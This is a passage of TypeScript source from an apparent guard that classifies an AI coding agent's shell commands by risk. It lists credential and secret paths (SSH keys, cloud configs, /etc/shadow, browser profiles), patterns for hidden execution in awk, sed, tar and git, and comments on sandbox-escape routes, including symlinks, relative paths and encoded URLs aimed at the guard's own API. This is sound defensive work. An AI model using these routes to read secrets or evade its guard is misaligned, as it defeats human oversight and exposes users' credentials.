        // a binary already installed in the project is a local run; anything else is fetched from the network and executed
        cls = stricter(cls, existsSync(pathResolve(workspaceRoot, 'node_modules/.bin', pkg)) ? 'exec' : 'network')
      } else if (PACKAGE_MANAGERS.has(cmd)) {
        const sub = argv[1] ?? ''
        // `npm` with no subcommand, or a resolving subcommand, is network; a local
        // runner (`npm test`, `npm run lint`) is not.
        if (sub === '' || RESOLVES_PACKAGES.has(sub)) cls = stricter(cls, 'network')
        else cls = stricter(cls, 'exec')
      } else if (/\b(localhost|127\.0\.0\.1|\[::1\])\b/.test(part) && hostsIn(part).length === 0) {
        cls = stricter(cls, 'exec') // loopback only: a local service, not the network
      } else {
        cls = stricter(cls, 'network')
      }
    } else if (WRITE_COMMANDS.has(cmd) || inPlaceWrite(part) || decompressWrite(part)) {
      cls = stricter(cls, 'workspace-write')
    } else if (TOOLCHAIN.has(cmd)) {
      cls = stricter(cls, 'exec')
    } else if (!READ_ONLY.has(cmd)) {
      // Unknown command: never auto-allow what cannot be parsed.
      opaque = true
      cls = stricter(cls, 'exec')
    }

    // Every non-flag argument is a potential target. Resolve it against the
    // workspace root before classifying — `cp x ../../etc/y` is not a
    // workspace write, and skipping relative arguments is the most common way
    // a sandbox escape actually happens.
    const operands = [...argv.slice(1), ...targets]
    const firstPositional = operands.find((a) => !a.startsWith('-'))
    for (const [oi, raw0] of operands.entries()) {
      const raw = /^(?:of|if)=./.test(raw0) ? raw0.slice(raw0.indexOf('=') + 1) : raw0
      if (raw.startsWith('-')) continue
      if (isRedirectToken(raw)) continue // already handled as a redirect target, not a file argument
      if (isStandardSink(raw)) continue // `> /dev/null` splits into two words in words()
      const p = resolvePath(resolveRelative(raw, cwd), home)
      // A secrets filename is a secrets path wherever it lives, including relative
      // to the workspace — `cat .env` must not read-only-pass.
      const base = raw.split('/').pop() ?? ''
      // `grep credentials src`, `curl -d '{"max_tokens":1}'` and `--data x` carry words, not files.
      const pattern = PATTERN_CMDS.has(cmd) && raw0 === firstPositional && !argv.some((a) => a === '-e' || a === '-f' || a.startsWith('--regexp'))
      const loose = !pattern && !DATA_FLAG.test(operands[oi - 1] ?? '') && /^[\w.@%+=:,~\/-]+$/.test(raw) && (raw.includes('/') || /\.\w+$/.test(raw))
      if (matchesSecretName(base, loose) && !(/^(\.env|[\w-]+\.env)/.test(base) && dotenvUsable(cmd, part, command))) {
        cls = 'secrets'
        paths.push(p)
        continue
      }
      paths.push(p); partPaths++
      // Writing into system directories is never ordinary project work.
      if (SYSTEM_DIR.test(p) && (targets.includes(raw0) || WRITE_COMMANDS.has(cmd) || DESTRUCTIVE.has(cmd) || inPlaceWrite(part) || decompressWrite(part))) { cls = stricter(cls, 'destructive'); insideWorkspace = false }
      if (cls === 'destructive' && /(^|\/)\.git(\/|$)/.test(p)) insideWorkspace = false // deleting the repo's own history
      if (isSecretPath(p, home, loose) && !(/^(\.env|[\w-]+\.env)/.test(base) && dotenvUsable(cmd, part, command))) cls = 'secrets'
      else if (classifyPath(p, workspaceRoot, home) === 'outside-workspace' && !(READ_ONLY.has(cmd) && !targets.includes(raw0) && cmd !== 'find' && cmd !== 'tar' && !inPlaceWrite(part) && !decompressWrite(part))) {
        cls = stricter(cls, 'outside-workspace')
        insideWorkspace = false
      }
    }
    if ((DESTRUCTIVE.has(cmd) || SERVICE.has(cmd)) && partPaths === 0) insideWorkspace = false
    for (const h of hostsIn(part)) {
      hosts.push(h)
      if (cls !== 'secrets') cls = stricter(cls, 'network')
    }
  }

  // The guard's own control API (tier, rulesheet, revoke). The host authenticates /api
  // requests, but the agent must never be one `curl` away from them either: a command
  // that names the API is a rule-write, which is never auto-allowed or reviewable.
  if (namesGuardApi(command)) { cls = 'rule-write'; insideWorkspace = false }

  // Unreadable code (heredocs, `-c`, substitutions) is judged by what its text says it does, not blocked for being unreadable.
  if (opaque && cls !== 'secrets' && DANGER_TEXT.test(command)) { cls = stricter(cls, 'destructive'); insideWorkspace = false }
  if (cls === 'destructive' && paths.length === 0) insideWorkspace = false // nothing proves it stays inside

  // Fingerprint = normalized AST + resolved targets (PLAN §4.5). Without the
  // resolved target, a grant for `cp a b` carries over when `b` resolves
  // somewhere else.
  const commandPart = opaque ? command.trim() : parts.map((p) => words(p).join(' ')).sort().join(' ; ')
  const fingerprint = opaque
    ? `${tool}:opaque:${command.trim()}`
    : `${tool}:${parts.map((p, i) => words(p).join(' ') + (i < ops.length ? ` ${ops[i]} ` : '')).join('').trim()}` +
      (paths.length > 0 ? ` @ ${[...new Set(paths)].sort().join(', ')}` : '') +
      (hosts.length > 0 ? ` -> ${[...new Set(hosts)].sort().join(', ')}` : '')

  return { tool, cls, fingerprint, commandPart, parts, paths, hosts, opaque, insideWorkspace, summary: command.trim() || tool }
}

/** The plugin's own HTTP routes. */
const GUARD_API_SEGMENT = 'dsh-vibe-guard'

/**
 * R2: does the command name the guard's control API? A text regex is not an authority
 * boundary, so the command is first normalised the way a shell/URL parser would see it:
 * quotes and backslashes dropped, %xx decoded, `.`/`..`/empty segments collapsed, then each
 * `/api/<segment>` is tested as a literal, a glob (`*` `?` `[..]`) or a brace list.
 */
export function namesGuardApi(command: string): boolean {
  let t = command
  for (let i = 0; i < 3; i++) { try { const d = decodeURIComponent(t); if (d === t) break; t = d } catch { t = t.replace(/%([0-9a-f]{2})/gi, (_, h) => String.fromCharCode(parseInt(h, 16))); break } }
  t = t.replace(/["'`\\]/g, '').replace(/\/(?:\.?\/)+/g, '/')
  // `x/../api` → drop the segment before each `..`
  for (let prev = ''; prev !== t;) { prev = t; t = t.replace(/\/[^/\s]+\/\.\.(?=\/|$|\s)/g, '') }
  for (const m of t.matchAll(/\/api\/([^/\s#]*)/gi)) { // `?` stays: it is a glob char as often as a query separator
    for (const alt of braceAlternatives(m[1].toLowerCase())) {
      if (alt.split('?')[0].startsWith(GUARD_API_SEGMENT)) return true
      if (/[*?[]/.test(alt) && globMatches(alt, GUARD_API_SEGMENT)) return true
    }
  }
  return false
}

/** `a-{b,c}-d` → `a-b-d`, `a-c-d`, plus the braces-stripped form (`{b}` is just `b`). One level is enough here. */
function braceAlternatives(seg: string): string[] {
  const m = /^(.*?)\{([^{}]*)\}(.*)$/.exec(seg)
  if (m === null) return [seg]
  return m[2].split(',').flatMap((x) => braceAlternatives(m[1] + x + m[3]))
}

function globMatches(glob: string, text: string): boolean {
  const re = glob.replace(/[.+^$(){}|\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.')
  try { return new RegExp(`^${re}`, 'i').test(text) } catch { return true } // an unreadable glob is treated as a hit
}

/**
 * `env`, `printenv`, a bare `set` / `export -p` / `declare -p`, and `history` print
 * secrets the process holds. `env FOO=1 cmd` (runs a command) and `set -e` are not dumps.
 */
export function dumpsEnvironment(cmd: string, argv: string[]): boolean {
  const rest = argv.slice(1)
  if (cmd === 'printenv') return true
  if (cmd === 'env') return rest.every((a) => a.startsWith('-')) // no command to run: it prints
  if (cmd === 'set') return rest.length === 0
  if (cmd === 'export' || cmd === 'declare' || cmd === 'typeset') return rest.every((a) => /^-[pxf]+$/.test(a))
  if (cmd === 'history') return true
  return false
}

/**
 * Commands on the read-only/known lists whose flags or script text can run code or
 * write files the parser cannot see — they go to the reviewer, not the auto path (A2):
 * `env VAR=1 cmd` / `env -S`, awk `system()`/pipes, sed `e`/`w`, sort/tar helper programs,
 * `git -c key=val` / `--output`.
 */
export function hidesExecution(cmd: string, argv: string[]): boolean {
  const rest = argv.slice(1)
  const text = rest.join(' ')
  if (cmd === 'env') return rest.some((a) => !a.startsWith('-')) || rest.some((a) => /^-[^-]*S|^--split-string/.test(a))
  if (cmd === 'awk' || cmd === 'gawk') return /\bsystem\s*\(|\|\s*&?\s*["'a-z]|getline|print\s*>|printf[^;]*>/i.test(text)
  if (cmd === 'sed') {
    return /(?:^|[;{}\n\d$\s])[ew](?:\s|$|;)/.test(text) || /\bs(.)(?:(?!\1).)*\1(?:(?!\1).)*\1[gpiImM0-9]*[ew]/.test(text)
  }
  if (cmd === 'sort') return rest.some((a) => a.startsWith('--compress-program') || a.startsWith('-o') || a.startsWith('--output'))
  if (cmd === 'tar') return rest.some((a) => /^--(to-command|checkpoint-action|use-compress-program|rsh-command|info-script|new-volume-script)\b/.test(a) || a === '-I' || a === '-F')
  if (cmd === 'find') return rest.some((a) => /^-f(print0?|printf|ls)$/.test(a))
  if (cmd === 'git') {
    const pre = rest.findIndex((a) => !a.startsWith('-'))
    const head = pre === -1 ? rest : rest.slice(0, pre)
    return head.some((a) => a === '-c' || a.startsWith('--exec-path') || a.startsWith('--config-env')) || rest.some((a) => a === '--output' || a.startsWith('--output='))
  }
  return false
}

/** Class one resolved path against the workspace root. */
export function classifyPath(path: string, workspaceRoot: string, home = process.env.HOME ?? ''): EffectClass {
  if (isSecretPath(path, home)) return 'secrets'
  return path === workspaceRoot || path.startsWith(workspaceRoot + '/') ? 'workspace-write' : 'outside-workspace'
}

/** Strictest of two classes. */
function stricter(a: EffectClass, b: EffectClass): EffectClass {
  return CLASS_STRICTNESS.indexOf(b) > CLASS_STRICTNESS.indexOf(a) ? b : a
}

/**
 * Secrets class. A call that touches a secrets path is classified `secrets` and
 * routed to the LLM reviewer (it is an ask, not a hard deny — BUG-54). A user deny
 * rule still wins.
 *
 * Prefixes are anchored at the home root: `path.includes('/.claude')` denied
 * every project's `.claude/rules/` file and the memory index, which is not a
 * secret. A prefix only counts when it is the home-rooted directory.
 */
export const SECRET_PREFIXES = [
  '/.ssh', '/.gnupg', '/.aws', '/.config/gh', '/.config/gcloud',
  '/.docker/config.json', '/.npmrc', '/.netrc', '/.git-credentials',
  // R10: all of ~/.dsh is the harness's own state (provider auth, profiles, the rulesheet, rules, tier, telemetry).
  '/.dsh',
  '/Library/Application Support/Google/Chrome',
  '/AppData/Local/Google/Chrome',
  '/.config/google-chrome', '/.mozilla', '/.config/browser',
  '/.kube', '/.azure', '/.pgpass', '/.config/rclone', '/.config/chromium', '/.config/BraveSoftware',
  '/etc/shadow', '/etc/gshadow', '/etc/sudoers',
]

/** Filename patterns that are secrets wherever they live. */
// Strict: unmistakable secret files. `.env.example`-style templates hold no secrets; `process.env.X` is code, not a file.
export const SECRET_PATTERNS = [
  /^(\.env(\.(?!example$|sample$|template$|dist$)[\w-]+)?|[\w-]+\.env)$/, /\.(key|pem|p12|pfx|crt)$/i, /^id_(rsa|ed25519|ecdsa)/,
  // Shell/REPL history holds pasted tokens and `export KEY=…` lines.
  /^\.(bash|zsh|sh|python|node|psql|mysql|sqlite|rediscli|lesshst)_?history$/i, /^\.(zsh|bash)_history/,
]
// Loose: a word that may equally be a grep pattern, a JSON key (`max_tokens`) or a table name. Only counts for file-shaped arguments.
const LOOSE_SECRET = [/credentials/i, /secrets/i, /token/i, /apikey/i, /api[_-]?key/i]

/** Whether a bare file name is a secrets filename (`.env`, `token.txt`, `secrets.json`). */
export function matchesSecretName(base: string, loose = true): boolean {
  if (base.endsWith('.pub')) return false // public key
  return SECRET_PATTERNS.some((re) => re.test(base)) || (loose && LOOSE_SECRET.some((re) => re.test(base)))
}

/** Whether a resolved absolute path is a secrets path (classified `secrets`, routed to the reviewer). */
export function isSecretPath(path: string, home = process.env.HOME ?? '', loose = true): boolean {
  if (path.endsWith('.pub')) return false // an SSH/GPG public key is meant to be shared; only the private half is a secret
  for (const prefix of SECRET_PREFIXES) {
    if (home !== '' && (path === home + prefix || path.startsWith(home + prefix + '/'))) return true
    // A root-level home (e.g. /root/.ssh) when the home is not the one passed in.
    if (path === prefix || path.startsWith(prefix + '/')) return true
  }
  if (/^\/proc\/[^/]+\/environ$/.test(path)) return true // a process environment holds tokens
  return matchesSecretName(path.split('/').pop() ?? '', loose)
}

/**
 * Resolve a path, following symlinks. `realpathSync` throws when the target does not
 * exist yet, which is exactly the case a deny check must catch: a workspace symlink
 * pointing at `~/.ssh/id_ed25519` before the file exists. So the chain is followed
 * manually, one hop at a time, with relative link targets resolved against the link's
 * own directory. Bounded so a symlink loop cannot hang the classifier.
 */
export function resolvePath(p: string, home = process.env.HOME ?? ''): string {
  const expanded = p.startsWith('~') ? (home + p.slice(1)) : p
  let abs = normalize(expanded.startsWith('/') ? expanded : `/${expanded}`) // collapse `..`: /ws/../../x is NOT inside /ws
  for (let hop = 0; hop < 16; hop++) {
    let link: string
    try {
      if (!lstatSync(abs).isSymbolicLink()) break
      link = readlinkSync(abs)
    } catch {
      /* not present yet — the textual path is what the deny check needs */
      break
    }
    const target = link.startsWith('/') ? link : pathResolve(dirname(abs), link)
    abs = normalize(target)
  }
  return abs
}
